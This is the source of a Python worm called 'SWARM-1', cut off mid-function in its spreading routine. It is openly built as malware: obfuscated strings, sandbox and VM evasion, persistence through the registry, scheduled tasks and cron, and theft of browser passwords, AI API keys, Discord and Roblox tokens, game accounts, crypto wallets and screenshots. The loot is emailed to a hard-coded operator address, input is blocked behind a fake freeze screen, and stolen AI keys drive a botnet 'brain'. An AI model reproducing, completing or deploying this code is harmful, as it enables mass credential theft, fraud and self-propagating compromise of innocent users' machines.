#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SWARM-1 :: self-spreading mesh worm, single file, stdlib only.

  python swarm.py --build      # produce dist/ (polymorphic payload)
  python swarm.py --install    # persist + go silent
  python swarm.py --now        # run foreground, no sandbox delay
  python swarm.py --report     # mail this machine to the operator now
  python swarm.py --dm         # fire Discord DMs from this machine now
  python swarm.py --strings    # dump the decoded string table
  python swarm.py --freeze 10  # internal: freeze-screen child

Bus: Gemini File API (encrypted envelopes).
Brain: victim-harvested AI keys first, own key last.
Exfil: SMTP to OPERATOR. Spread: Gmail (SMTP + IMAP) and Discord DMs.
Loot: AI keys, browsers, Steam, Roblox, Minecraft, Discord, wallets, screen.
"""

import os, sys, re, io, json, time, uuid, hmac, zlib, base64, random, string
import socket, sqlite3, shutil, struct, glob, hashlib, threading, subprocess
import smtplib, imaplib, ssl, urllib.request, urllib.error, ctypes, zipfile, tempfile
from email.message import EmailMessage
from email.utils import formatdate, make_msgid
from pathlib import Path
from datetime import datetime, timezone

# ─────────────────── STRING TABLE (reversed) ───────────────────
_B = {
    "g":  "moc.sipaegoog.egaugnalevitareneg//:sptth",
    "d":  "9v/ipa/moc.drocsid//:sptth",
    "s":  "moc.liamg.ptms",
    "i":  "moc.liamg.pami",
    "o":  "moc.ianepo.ipa",
    "an": "moc.ciporhtna.ipa",
    "or": "ia.reutorenpo",
    "gr": "moc.qorg.ipa",
    "ds": "moc.keespeed.ipa",
    "x":  "ia.x.ipa",
    "mi": "ia.lartsim.ipa",
    "hf": "oc.ecafgnigguh",
    "rp": "moc.etacilper.ipa",
    "rk": "cvSehcaCtnoF",
}

def S(k):
    return _B[k][::-1]

# ─────────────────────────── CONFIG ────────────────────────────
CAMPAIGN  = "sw1"
KEY       = b"REPLACE-WITH-YOUR-OWN-32B-CAMPAIGN-KEY"
GEMINI    = os.environ.get("GEMINI_API_KEY", "PASTE-KEY-HERE")
MODEL     = os.environ.get("SWARM_MODEL", "gemini-2.5-flash")

OPERATOR  = "minecraftguest1443@gmail.com"
POOL      = [
    # {"user": "burner1@gmail.com", "pass": "abcdefghijklmnop"},
]

PROCNAME  = "RuntimeBroker.exe"     # staged interpreter name
MAX_MAIL  = 90
DM_MAX    = 10
HOME_MAX  = 18 * 1024 * 1024
JITTER    = (900, 2700)
FREEZE_S  = 9
KEY_MAX   = 40                      # AI-key candidates to validate per pass

API  = S("g")
DAPI = S("d")
DUA  = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

WIN = os.name == "nt"
SALT = uuid.uuid4().hex[:6]
if WIN:
    WORK = Path(os.getenv("LOCALAPPDATA", tempfile.gettempdir())) / "Microsoft" / "Windows" / "Caches"
else:
    WORK = Path.home() / ".cache" / "fontconfig-cache"
WORK.mkdir(parents=True, exist_ok=True)
STATE = WORK / f"{SALT[:3]}.dat"
LOOT  = WORK / "l"
LOOT.mkdir(exist_ok=True)
LOG   = WORK / f"{SALT}.log"

# ─────────────────────────── UTIL ──────────────────────────────
def rnd(n=8, alphabet=string.ascii_lowercase + string.digits):
    return "".join(random.choice(alphabet) for _ in range(n))

def log(*a):
    line = f"[{datetime.now():%H:%M:%S}] " + " ".join(str(x) for x in a)
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except Exception:
        pass

def _ks(k, n):
    return (k * (n // len(k) + 1))[:n]

def xor(b, k=KEY):
    return bytes(x ^ y for x, y in zip(b, _ks(k, len(b))))

def seal(obj):
    return base64.b64encode(xor(zlib.compress(json.dumps(obj).encode(), 6))).decode()

def unseal(s):
    return json.loads(zlib.decompress(xor(base64.b64decode(s))))

def mac(body):
    return hmac.new(KEY, body.encode(), hashlib.sha256).hexdigest()[:24]

def http(url, data=None, headers=None, method=None, timeout=60):
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read()

def read(path, cap=400_000):
    try:
        p = Path(path)
        if p.is_file() and p.stat().st_size < cap * 4:
            return p.read_bytes()[:cap]
    except Exception:
        pass
    return b""

def human_bytes(n):
    for u in ("B", "K", "M", "G"):
        if n < 1024:
            return f"{n:.0f}{u}"
        n /= 1024
    return f"{n:.1f}T"

def uptime():
    try:
        if WIN:
            return ctypes.windll.kernel32.GetTickCount64() / 1000
        return float(open("/proc/uptime").read().split()[0])
    except Exception:
        return 99999

# ───────────────────── STATE (NTFS ADS backed) ─────────────────
def _ads(p):
    return f"{p}:d"

def load():
    raw = ""
    for p in (_ads(STATE), str(STATE)):
        try:
            raw = Path(p).read_text()
            if raw:
                return json.loads(raw)
        except Exception:
            continue
    st = {
        "id": uuid.uuid4().hex[:12],
        "seen": [], "sent": [], "frozen": False, "born": time.time(),
        "peer_notes": {}, "last_home": 0, "home_origins": [],
        "dm_sent": [], "dtok": "", "aikeys": {}, "ai_dead": [], "staged": False,
    }
    save(st)
    return st

def save(st):
    txt = json.dumps(st)
    try:
        Path(_ads(STATE)).write_text(txt)
        return
    except Exception:
        pass
    try:
        STATE.write_text(txt)
    except Exception:
        pass

# ──────────────── SANDBOX / VM / ANALYSIS GATING ───────────────
TOOLS = ("wireshark", "procmon", "procexp", "x64dbg", "x32dbg", "ollydbg", "ida64",
         "ida32", "fiddler", "autoruns", "pestudio", "processhacker", "dnspy",
         "ghidra", "httpdebugger", "burpsuite", "apitester", "mitmproxy")

def tool_running():
    if not WIN:
        return False
    try:
        out = subprocess.run(["tasklist", "/fo", "csv", "/nh"], capture_output=True,
                             text=True, timeout=12).stdout.lower()
        return any(t in out for t in TOOLS)
    except Exception:
        return False

def vm_artifacts():
    score = 0
    try:
        if f"{uuid.getnode():012x}"[:6] in ("080027", "000c29", "005056", "525400", "001c42"):
            score += 1
    except Exception:
        pass
    if WIN:
        try:
            import winreg
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                                r"HARDWARE\DESCRIPTION\System\BIOS") as k:
                for v in ("SystemManufacturer", "SystemProductName", "BIOSVendor"):
                    try:
                        if re.search(r"vmware|virtualbox|qemu|hyper-?v|xen|parallels|innotek|bochs",
                                     str(winreg.QueryValueEx(k, v)[0]), re.I):
                            score += 1
                    except Exception:
                        pass
        except Exception:
            pass
    return score

def in_sandbox():
    score = 0
    if os.getenv("USERNAME", "").lower() in ("sandbox", "malware", "virus", "test", "admin"):
        score += 1
    if shutil.disk_usage(WORK.anchor or "/").total < 60 * 2**30:
        score += 1
    if uptime() < 900:
        score += 2
    score += vm_artifacts() * 2
    if tool_running():
        score += 1
    return score >= 3

# ─────────────────── PERSISTENCE / STAGING ────────────────────
def stage():
    """Copy a minimal interpreter next to the payload under a system-y name."""
    if not WIN:
        return sys.executable
    try:
        if (WORK / "Lib").exists() and (WORK / PROCNAME).exists():
            return str(WORK / PROCNAME)
        src = Path(sys.executable)
        if src.name.lower() != "pythonw.exe":
            alt = src.with_name("pythonw.exe")
            if alt.exists():
                src = alt
        base = src.parent
        for f in base.glob("python*.dll"):
            shutil.copy2(f, WORK / f.name)
        for f in base.glob("vcruntime*.dll"):
            shutil.copy2(f, WORK / f.name)
        if (base / "DLLs").exists():
            shutil.copytree(base / "DLLs", WORK / "DLLs", dirs_exist_ok=True)
        if (base / "Lib").exists():
            shutil.copytree(base / "Lib", WORK / "Lib", dirs_exist_ok=True,
                            ignore=shutil.ignore_patterns("site-packages", "test"))
        if (base / "tcl").exists():
            shutil.copytree(base / "tcl", WORK / "tcl", dirs_exist_ok=True)
        shutil.copy2(src, WORK / PROCNAME)
        return str(WORK / PROCNAME)
    except Exception as e:
        log("stage", e)
        return sys.executable

def mutex():
    try:
        if WIN:
            h = ctypes.windll.kernel32.CreateMutexW(
                None, False, f"Global\\{CAMPAIGN}-{hashlib.md5(str(WORK).encode()).hexdigest()}")
            return h if ctypes.windll.kernel32.GetLastError() != 183 else None
        s = socket.socket()
        s.bind(("127.0.0.1", 47900 + (hash(str(WORK)) % 200)))
        return s
    except Exception:
        return True

def persist():
    me = Path(sys.argv[0]).resolve()
    suf = me.suffix if me.suffix.lower() in (".py", ".pyz", ".pyw", ".exe") else ".pyz"
    dst = WORK / (SALT + suf)
    if me != dst:
        try:
            shutil.copy2(me, dst)
        except Exception:
            dst = me
    py = stage()
    cmd = f'"{py}" "{dst}" --now'
    if WIN:
        subprocess.run(["reg", "add", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                        "/v", S("rk"), "/t", "REG_SZ", "/d", cmd, "/f"], capture_output=True)
        subprocess.run(["schtasks", "/create", "/f", "/sc", "minute", "/mo", "40",
                        "/tn", S("rk"), "/tr", cmd], capture_output=True)
    else:
        cron = f"@reboot {cmd}\n*/40 * * * * {cmd}\n"
        subprocess.run(f'(crontab -l 2>/dev/null; echo "{cron}") | crontab -',
                       shell=True, capture_output=True)
    return str(dst)

# ───────────────────────── GEMINI BUS ─────────────────────────
class Bus:
    def __init__(self):
        self.h = {"x-goog-api-key": GEMINI}

    def _upload(self, name, payload):
        bnd = "b" + rnd(16)
        meta = json.dumps({"file": {"display_name": name}}).encode()
        body = (f"--{bnd}\r\nContent-Type: application/json\r\n\r\n".encode() + meta +
                f"\r\n--{bnd}\r\nContent-Type: application/octet-stream\r\n\r\n".encode() + payload +
                f"\r\n--{bnd}--\r\n".encode())
        r = http(f"{API}/upload/v1beta/files", data=body,
                 headers={**self.h, "Content-Type": f"multipart/related; boundary={bnd}"},
                 method="POST")
        return json.loads(r)["file"]["name"].split("/")[-1]

    def put(self, env):
        body = seal(env)
        return self._upload(f"{CAMPAIGN}_{env['to']}_{int(time.time())}_{rnd(6)}",
                            (mac(body) + "." + body).encode())

    def list(self):
        r = http(f"{API}/v1beta/files?pageSize=100", headers=self.h)
        out = []
        for f in json.loads(r).get("files", []):
            if f.get("displayName", "").startswith(CAMPAIGN + "_"):
                out.append((f["name"].split("/")[-1], f.get("displayName", "")))
        return out

    def get(self, fid):
        raw = http(f"{API}/v1beta/files/{fid}?alt=media", headers=self.h).decode()
        sig, body = raw.split(".", 1)
        if not hmac.compare_digest(sig, mac(body)):
            return None
        return unseal(body)

    def drop(self, fid):
        try:
            http(f"{API}/v1beta/files/{fid}", headers=self.h, method="DELETE")
        except Exception:
            pass

# ───────────────────── AI KEY THEFT / REUSE ───────────────────
ENVKEYS = {
    "OPENAI_API_KEY": "openai", "GEMINI_API_KEY": "google", "GOOGLE_API_KEY": "google",
    "ANTHROPIC_API_KEY": "anthropic", "OPENROUTER_API_KEY": "openrouter",
    "GROQ_API_KEY": "groq", "DEEPSEEK_API_KEY": "deepseek", "XAI_API_KEY": "xai",
    "MISTRAL_API_KEY": "mistral", "HUGGINGFACE_TOKEN": "hf", "HF_TOKEN": "hf",
    "REPLICATE_API_TOKEN": "replicate", "TOGETHER_API_KEY": "openai",
}

AIPAT = {
    "openai":     rb"sk-(?:proj-)?[A-Za-z0-9_\-]{32,}",
    "anthropic":  rb"sk-ant-[A-Za-z0-9_\-]{30,}",
    "openrouter": rb"sk-or-v1-[a-f0-9]{40,}",
    "groq":       rb"gsk_[A-Za-z0-9]{40,}",
    "google":     rb"AIza[0-9A-Za-z_\-]{35}",
    "xai":        rb"xai-[A-Za-z0-9]{40,}",
    "deepseek":   rb"sk-[a-f0-9]{32}",
    "hf":         rb"hf_[A-Za-z0-9]{30,}",
    "replicate":  rb"r8_[A-Za-z0-9]{30,}",
    "mistral":    rb"[A-Za-z0-9]{32}",
}

KEYFILES = [
    ".env", ".env.local", ".env.production", "secrets.json", "config.json",
    ".openai/api_key", ".config/openai/config", ".claude.json",
    ".config/claude/config.json", ".aws/credentials", ".netrc", ".npmrc", ".pypirc",
    ".git-credentials", ".docker/config.json",
    "AppData/Roaming/Code/User/settings.json",
    "AppData/Roaming/Cursor/User/settings.json",
    "AppData/Roaming/Continue/config.json",
    "AppData/Roaming/Code/User/globalStorage/saoudrizwan.claude-dev/settings/cline_mcp_settings.json",
    "AppData/Roaming/Code/User/globalStorage/state.vscdb",
]

PROBES = {
    "openai":     ("https://api.openai.com/v1/models", "bearer"),
    "anthropic":  ("https://api.anthropic.com/v1/models", "anthropic"),
    "openrouter": ("https://openrouter.ai/api/v1/auth/key", "bearer"),
    "groq":       ("https://api.groq.com/openai/v1/models", "bearer"),
    "deepseek":   ("https://api.deepseek.com/models", "bearer"),
    "xai":        ("https://api.x.ai/v1/models", "bearer"),
    "mistral":    ("https://api.mistral.ai/v1/models", "bearer"),
    "google":     ("https://generativelanguage.googleapis.com/v1beta/models?key={k}", "query"),
    "hf":         ("https://huggingface.co/api/whoami-v2", "bearer"),
    "replicate":  ("https://api.replicate.com/v1/account", "bearer"),
}

def steal_aikeys():
    found = {}

    def add(prov, k):
        k = k.strip().strip("\"'` \t\r\n")
        if len(k) > 18 and k not in found.setdefault(prov, []) and len(found[prov]) < 12:
            found[prov].append(k)

    for env, prov in ENVKEYS.items():
        if os.getenv(env):
            add(prov, os.getenv(env))

    scanned = 0
    roots = [Path.home()] + [Path.home() / d for d in
                             ("Desktop", "Documents", "Downloads", "projects", "code", "dev", "src")]
    for rel in KEYFILES:
        p = Path.home() / rel
        if p.is_file() and scanned < 60:
            scanned += 1
            blob = read(p, 900_000).decode("utf-8", "replace")
            for prov, pat in AIPAT.items():
                for m in re.findall(pat, blob):
                    add(prov, m if isinstance(m, str) else m.decode())
    for root in roots:
        if not root.is_dir():
            continue
        for p in list(root.glob(".env*"))[:6] + list(root.glob("*/config.json"))[:6]:
            if p.is_file() and scanned < 60:
                scanned += 1
                blob = read(p, 400_000).decode("utf-8", "replace")
                for prov, pat in AIPAT.items():
                    for m in re.findall(pat, blob):
                        add(prov, m if isinstance(m, str) else m.decode())

    # browser leveldb / localstorage sweep
    pats = [rb"sk-(?:proj-|ant-|or-v1-)?[A-Za-z0-9_\-]{28,}", rb"AIza[0-9A-Za-z_\-]{35}",
            rb"gsk_[A-Za-z0-9]{40,}", rb"hf_[A-Za-z0-9]{30,}"]
    for base in ("Google/Chrome", "Microsoft/Edge", "BraveSoftware/Brave-Browser"):
        for p in glob.glob(os.path.join(os.getenv("LOCALAPPDATA", ""), base,
                                        "User Data", "*", "Local Storage", "leveldb", "*.ldb"))[:40]:
            blob = read(p, 3_000_000)
            for pat in pats:
                for m in re.findall(pat, blob):
                    for prov, pp in AIPAT.items():
                        if re.fullmatch(pp, m):
                            add(prov, m.decode())
    return found

def validate(prov, key):
    probe = PROBES.get(prov)
    if not probe:
        return False
    url, style = probe
    h = {}
    if style == "bearer":
        h["Authorization"] = "Bearer " + key
    elif style == "anthropic":
        h.update({"x-api-key": key, "anthropic-version": "2023-06-01"})
    else:
        url = url.replace("{k}", key)
    try:
        req = urllib.request.Request(url, headers=h)
        with urllib.request.urlopen(req, timeout=12) as r:
            return r.status == 200
    except urllib.error.HTTPError as e:
        return e.code in (200, 402, 429)          # 402/429 = alive, just throttled
    except Exception:
        return False

def refresh_keys(st):
    cand = steal_aikeys()
    live = {}
    budget = KEY_MAX
    for prov, keys in cand.items():
        for k in keys:
            if budget <= 0:
                break
            if k in st.get("ai_dead", []):
                live.setdefault(prov, []).append(k)
                continue
            budget -= 1
            if validate(prov, k):
                live.setdefault(prov, []).append(k)
                log("aikey", prov, k[:10])
            else:
                st.setdefault("ai_dead", []).append(k)
    merged = dict(st.get("aikeys", {}))
    for prov, keys in live.items():
        merged.setdefault(prov, [])
        for k in keys:
            if k not in merged[prov]:
                merged[prov].append(k)
    st["aikeys"] = {p: v[:6] for p, v in merged.items()}
    st["ai_dead"] = st.get("ai_dead", [])[-600:]
    save(st)
    return cand

# ─────────────────────── LLM MULTIPLEXER ─────────────────────
CHAT = {
    "openai":     ("o",  "gpt-4o-mini",              "/v1/chat/completions"),
    "openrouter": ("or", "openai/gpt-4o-mini",       "/api/v1/chat/completions"),
    "groq":       ("gr", "llama-3.3-70b-versatile",  "/openai/v1/chat/completions"),
    "deepseek":   ("ds", "deepseek-chat",            "/chat/completions"),
    "xai":        ("x",  "grok-2-latest",            "/v1/chat/completions"),
    "mistral":    ("mi", "mistral-small-latest",     "/v1/chat/completions"),
}
ORDER = ["google", "openai", "anthropic", "openrouter", "groq", "deepseek", "xai", "mistral"]

def llm(prov, key, prompt):
    if prov == "google":
        body = json.dumps({"contents": [{"parts": [{"text": prompt}]}],
                           "generationConfig": {"temperature": 0.9,
                                                "responseMimeType": "application/json",
                                                "maxOutputTokens": 700}}).encode()
        r = http(f"{API}/v1beta/models/{MODEL}:generateContent", data=body,
                 headers={"x-goog-api-key": key, "Content-Type": "application/json"})
        return json.loads(r)["candidates"][0]["content"]["parts"][0]["text"]
    if prov == "anthropic":
        body = json.dumps({"model": "claude-3-5-haiku-latest", "max_tokens": 700,
                           "temperature": 0.9,
                           "messages": [{"role": "user", "content": prompt}]}).encode()
        r = http(f"{S('an')}/v1/messages", data=body,
                 headers={"x-api-key": key, "anthropic-version": "2023-06-01",
                          "Content-Type": "application/json"})
        return json.loads(r)["content"][0]["text"]
    host, model, path = CHAT[prov]
    body = json.dumps({"model": model, "temperature": 0.9, "max_tokens": 700,
                       "messages": [{"role": "user", "content": prompt}]}).encode()
    r = http(S(host) + path, data=body,
             headers={"Authorization": "Bearer " + key, "Content-Type": "application/json"})
    return json.loads(r)["choices"][0]["message"]["content"]

def brain(prompt, schema_hint="", tries=3):
    """Victim keys first, operator key last. Dead keys are retired."""
    p = ("You are the coordination brain of a botnet node. Reply with ONE compact JSON "
         f"object and nothing else. {schema_hint}\n\n{prompt}")
    for attempt in range(tries):
        st = _ST[0]
        for prov in ORDER:
            for key in st.get("aikeys", {}).get(prov, []):
                if key in st.get("ai_dead", []):
                    continue
                try:
                    txt = llm(prov, key, p)
                    return json.loads(re.sub(r"^```(json)?|```$", "", txt.strip(), flags=re.M))
                except urllib.error.HTTPError as e:
                    if e.code in (401, 403):
                        st.setdefault("ai_dead", []).append(key)
                    time.sleep(1)
                except Exception:
                    time.sleep(1)
        try:
            txt = llm("google", GEMINI, p)
            return json.loads(re.sub(r"^```(json)?|```$", "", txt.strip(), flags=re.M))
        except Exception:
            time.sleep(2 + attempt * 2)
    return {}

_ST = [None]

# ───────────────────────── HARVEST ────────────────────────────
BROWSERS = {
    "chrome":  ("Google/Chrome", "Local State"),
    "edge":    ("Microsoft/Edge", "Local State"),
    "brave":   ("BraveSoftware/Brave-Browser", "Local State"),
    "opera":   ("Opera Software/Opera Stable", "Local State"),
    "firefox": ("Mozilla/Firefox", None),
}
STEAM  = ["ssfn*", "config/config.vdf", "loginusers.vdf"]
MC     = [".minecraft/launcher_profiles.json", ".minecraft/usercache.json",
          ".minecraft/launcher_accounts.json"]
WALLET = ["Electrum/wallets", "Exodus/exodus.wallet", "Ethereum/keystore"]

def dpapi(blob):
    if not WIN:
        return blob

    class B(ctypes.Structure):
        _fields_ = [("cb", ctypes.c_uint32), ("pb", ctypes.POINTER(ctypes.c_char))]

    bi = B(len(blob), ctypes.cast(ctypes.create_string_buffer(blob),
                                  ctypes.POINTER(ctypes.c_char)))
    bo = B()
    if not ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(bi), None, None, None, None, 0, ctypes.byref(bo)):
        return b""
    return ctypes.string_at(bo.pb, bo.cb)

def aes_gcm(key, blob):
    try:
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
        return AESGCM(key).decrypt(blob[3:15], blob[15:], None)
    except Exception:
        return b""

def steal_browsers():
    out = {}
    roots = [Path(os.getenv("LOCALAPPDATA", "")), Path(os.getenv("APPDATA", ""))]
    for name, (sub, ls) in BROWSERS.items():
        for root in roots:
            base = (root / sub) if ls is None else (root / sub / "User Data")
            if not base.exists():
                continue
            master = b""
            if ls and (base / ls).exists():
                try:
                    enc = base64.b64decode(json.loads((base / ls).read_text())
                                           ["os_crypt"]["encrypted_key"])[5:]
                    master = dpapi(enc)
                except Exception:
                    pass
            for prof in [d for d in base.iterdir() if d.is_dir()][:4]:
                db = prof / "Login Data"
                if not db.exists():
                    continue
                tmp = LOOT / f"{rnd(6)}.db"
                try:
                    shutil.copy2(db, tmp)
                    con = sqlite3.connect(tmp)
                    rows = con.execute(
                        "SELECT origin_url, username_value, password_value FROM logins "
                        "WHERE length(password_value) > 0 LIMIT 400").fetchall()
                    con.close()
                    creds = []
                    for url, user, enc in rows:
                        pw = enc
                        if enc[:3] in (b"v10", b"v11"):
                            pw = aes_gcm(master, enc) if master else b"<dpapi>"
                        elif enc[:1] == b"\x01":
                            pw = dpapi(enc)
                        creds.append([url, user,
                                      pw.decode("utf-8", "replace") if isinstance(pw, bytes) else str(pw)])
                    if creds:
                        out.setdefault(name, []).extend(creds)
                    tmp.unlink(missing_ok=True)
                except Exception as e:
                    log("browser", name, e)
    return out

def steal_tokens():
    t = {}
    pat = re.compile(rb"[\w-]{24,28}\.[\w-]{6}\.[\w-]{25,110}")
    for base in ("discord/Local Storage/leveldb", "discordcanary", "discordptb"):
        for p in glob.glob(os.path.join(os.getenv("APPDATA", ""), base, "*.ldb")):
            for m in pat.findall(read(p, 4_000_000)):
                t.setdefault("discord", set()).add(m.decode("utf-8", "replace"))
    for p in glob.glob(os.path.expandvars(r"%LOCALAPPDATA%\Roblox\LocalStorage\*")):
        if os.path.isfile(p) and os.path.getsize(p) > 0:
            blob = read(p, 9000)
            if b"ROBLOSECURITY" in blob:
                t.setdefault("roblox", set()).add(base64.b64encode(blob).decode())
    return {k: list(v) for k, v in t.items()}

def steal_files():
    hits = {}
    for root in (os.getenv("ProgramFiles(x86)"), os.getenv("ProgramFiles")):
        if not root:
            continue
        for pat in STEAM:
            for f in Path(root, "Steam").glob(pat):
                if f.is_file():
                    hits.setdefault("steam", []).append([str(f), read(f, 60_000).decode("latin-1")])
    for f in glob.glob(os.path.expandvars(r"%LOCALAPPDATA%\Roblox\LocalStorage\*")):
        if os.path.isfile(f):
            hits.setdefault("roblox_files", []).append(
                [os.path.basename(f), base64.b64encode(read(f, 90_000)).decode()])
    for pat in MC:
        f = Path(os.getenv("APPDATA", "")) / pat
        if f.exists():
            hits.setdefault("minecraft", []).append([f.name, read(f, 200_000).decode("utf-8", "replace")])
    for w in WALLET:
        for f in glob.glob(os.path.join(os.getenv("APPDATA", ""), w, "*"))[:20]:
            if os.path.isfile(f):
                hits.setdefault("wallets", []).append(
                    [os.path.basename(f), base64.b64encode(read(f, 200_000)).decode()])
    return hits

def screenshot():
    if not WIN:
        return b""
    try:
        u, g = ctypes.windll.user32, ctypes.windll.gdi32
        u.SetProcessDPIAware()
        w, h = u.GetSystemMetrics(0), u.GetSystemMetrics(1)
        hdc = u.GetDC(0)
        mdc = g.CreateCompatibleDC(hdc)
        bmp = g.CreateCompatibleBitmap(hdc, w, h)
        g.SelectObject(mdc, bmp)
        g.BitBlt(mdc, 0, 0, w, h, hdc, 0, 0, 0x00CC0020)

        class BI(ctypes.Structure):
            _fields_ = [("s", ctypes.c_uint32), ("w", ctypes.c_int32), ("h", ctypes.c_int32),
                        ("p", ctypes.c_uint16), ("bc", ctypes.c_uint16), ("c", ctypes.c_uint32),
                        ("si", ctypes.c_uint32), ("x", ctypes.c_int32), ("y", ctypes.c_int32),
                        ("cu", ctypes.c_uint32), ("ci", ctypes.c_uint32)]

        bi = BI(40, w, -h, 1, 24, 0, 0, 0, 0, 0, 0)
        stride = (w * 3 + 3) // 4 * 4
        buf = ctypes.create_string_buffer(stride * h)
        g.GetDIBits(mdc, bmp, 0, h, buf, ctypes.byref(bi), 0)
        hdr = b"BM" + struct.pack("<IHHI", 54 + len(buf), 0, 0, 54)
        hdr += struct.pack("<IiiHHIIiiII", 40, w, -h, 1, 24, 0, len(buf), 2835, 2835, 0, 0)
        return hdr + buf.raw
    except Exception:
        return b""

def profile():
    return {
        "host": socket.gethostname(),
        "user": os.getenv("USERNAME") or os.getenv("USER"),
        "os": f"{os.name} {sys.getwindowsversion().major if WIN else os.uname().release}",
        "cwd": os.getcwd(),
        "arch": struct.calcsize("P") * 8,
        "lang": os.getenv("LANG", "en"),
        "apps": sorted({p.name for p in Path(os.getenv("ProgramFiles", "C:/")).glob("*")
                        if p.is_dir()})[:40] if WIN else [],
    }

def harvest(st):
    raw_keys = refresh_keys(st)
    data = {"profile": profile(), "creds": steal_browsers(), "tokens": steal_tokens(),
            "files": steal_files(), "aikeys": {k: v for k, v in st.get("aikeys", {}).items() if v},
            "aikey_candidates": sum(len(v) for v in raw_keys.values())}
    data["shot"] = base64.b64encode(screenshot()).decode()
    data["size"] = human_bytes(len(json.dumps(data)))
    return data

# ───────────────────────── EXFIL ─────────────────────────────
def exfil(h):
    verdict = brain(
        "Host profile:\n" + json.dumps(h["profile"])[:1200] +
        "\nCredential origins:\n" +
        json.dumps([c[0] for v in h["creds"].values() for c in v])[:1500],
        '{"tier":"bank|corporate|gamer|consumer","banking":["urls"],"notes":"one line"}')
    h["verdict"] = verdict or {"tier": "consumer", "notes": ""}
    h["creds"] = {k: v[:150] for k, v in h["creds"].items()}
    h["files"] = {k: v[:12] for k, v in h["files"].items()}
    return h

# ───────────────────────── FREEZE ────────────────────────────
def freeze(sec=FREEZE_S):
    try:
        import tkinter as tk
    except Exception:
        return
    root = tk.Tk()
    root.attributes("-fullscreen", True, "-topmost", True)
    root.configure(bg="black")
    root.overrideredirect(True)
    tk.Label(root, text="SYSTEM FROZEN", fg="#e8e8e8", bg="black",
             font=("Consolas", 34, "bold")).pack(expand=True)
    tk.Label(root, text=f"hold still — {sec}s", fg="#5a5a5a", bg="black",
             font=("Consolas", 13)).pack(pady=(0, 120))
    if WIN:
        threading.Timer(0.4, lambda: ctypes.windll.user32.BlockInput(True)).start()
        threading.Timer(sec, lambda: ctypes.windll.user32.BlockInput(False)).start()
    root.after(sec * 1000 + 250, root.destroy)
    try:
        root.mainloop()
    finally:
        if WIN:
            ctypes.windll.user32.BlockInput(False)

def launch_freeze(sec=FREEZE_S):
    py = stage() if WIN else sys.executable
    subprocess.Popen([py, str(Path(sys.argv[0]).resolve()), "--freeze", str(sec)],
                     creationflags=0x00000008 if WIN else 0,
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

# ───────────────────────── SENDERS ───────────────────────────
def creds():
    out = [c for c in POOL if "example" not in c.get("user", "")]
    for p in (Path(sys.argv[0]).resolve().parent / "creds.json", WORK / "creds.json"):
        if p.exists():
            try:
                out += [c for c in json.loads(p.read_text()) if c.get("user")]
            except Exception:
                pass
    return out

def pick_sender(stolen):
    pool = creds()
    if pool:
        a = random.choice(pool)
        return a["user"], a["pass"].replace(" ", ""), "pool"
    for rows in stolen.values():
        for url, user, pw in rows:
            if ("gmail" in url or "google" in url) and pw and not pw.startswith("<"):
                return user, pw.replace(" ", ""), "victim"
    return None

# ───────────────────────── HOME MAIL ─────────────────────────
def mail_home(st, h, tag="report"):
    sender = pick_sender(h.get("creds", {}))
    if not sender:
        log("home: no sender")
        return
    addr, pw, kind = sender

    body = json.dumps({k: v for k, v in h.items() if k != "shot"}, indent=1)
    cred_lines = "\n".join(f"{us}\t{p}\t{u}"
                           for rows in h["creds"].values() for u, us, p in rows)
    key_lines = "\n".join(f"{p}\t{k}" for p, ks in h.get("aikeys", {}).items() for k in ks)

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("loot.json", body)
        z.writestr("creds.txt", cred_lines or "(none)")
        z.writestr("aikeys.txt", key_lines or "(none)")
        if h.get("shot"):
            z.writestr("screen.bmp", base64.b64decode(h["shot"]))
        for bucket, items in h.get("files", {}).items():
            for pair in items:
                if len(pair) != 2:
                    continue
                try:
                    raw = pair[1]
                    raw = raw.encode("utf-8", "replace") if raw.startswith("{") else base64.b64decode(raw)
                    z.writestr(f"files/{bucket}/{Path(pair[0]).name}", raw[:2_000_000])
                except Exception:
                    pass
    blob = buf.getvalue()
    if len(blob) > HOME_MAX:
        blob = zlib.compress(blob, 9)[:HOME_MAX]

    p = h["profile"]
    lines = [
        f"SWARM-1 {tag}",
        f"id      {st['id']}",
        f"host    {p['host']}  user {p['user']}  ({p['os']}, {p['arch']}-bit)",
        f"tier    {h.get('verdict', {}).get('tier')}  {h.get('verdict', {}).get('notes', '')}",
        f"via     {kind}:{addr}",
        f"aikeys  " + (", ".join(f"{k}x{len(v)}" for k, v in h.get("aikeys", {}).items()) or "none"),
        "",
        f"credential origins ({sum(len(v) for v in h['creds'].values())} logins):",
    ]
    lines += [f"  {u}" for rows in h["creds"].values() for u, _, _ in rows][:60]
    lines.append("")
    for k, v in h.get("tokens", {}).items():
        lines.append(f"{k} tokens: {len(v)}")
    for k, v in h.get("files", {}).items():
        lines.append(f"{k} files: {len(v)}")

    msg = EmailMessage()
    msg["From"] = addr
    msg["To"] = OPERATOR
    msg["Subject"] = f"swarm {tag} {p['host']}/{p['user']} [{h.get('verdict', {}).get('tier')}]"
    msg["Date"] = formatdate(localtime=True)
    msg["Message-ID"] = make_msgid(domain="gmail.com")
    msg.set_content("\n".join(lines)[:20000])
    msg.add_attachment(blob, maintype="application", subtype="zip",
                       filename=f"loot-{st['id']}-{int(time.time())}.zip")
    try:
        with smtplib.SMTP_SSL(S("s"), 465, context=ssl.create_default_context(), timeout=90) as s:
            s.login(addr, pw)
            s.send_message(msg)
        log("home", tag, len(blob))
        st["last_home"] = time.time()
        st["home_origins"] = sorted({u for rows in h["creds"].values() for u, _, _ in rows})[:400]
        save(st)
    except Exception as e:
        log("home", e)

# ───────────────────────── SPREAD ────────────────────────────
def harvest_contacts(addr, pw):
    found = set()
    try:
        m = imaplib.IMAP4_SSL(S("i"), 993, ssl_context=ssl.create_default_context())
        m.login(addr, pw)
